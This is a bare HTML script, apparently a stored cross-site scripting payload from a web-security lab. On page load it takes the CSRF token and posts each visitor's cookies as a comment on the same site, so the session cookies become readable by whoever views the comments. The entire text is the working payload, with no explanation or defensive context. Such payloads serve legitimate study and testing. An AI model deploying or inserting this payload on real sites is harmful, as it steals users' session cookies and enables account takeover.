<script>
window.addEventListener("DOMContentLoaded", () => {


var token = document.getElementsByName('csrf')[0].value
var data = new FormData();


data.append("csrf", token) 
data.append("postId", 2)
data.append("comment", document.cookie)
data.append("name", "user1")
data.append("email", "user1@gmail.com")

fetch('post/comment', {
    method: "post",
    mode: "no-cors", 
    body: data
})
});
</script>


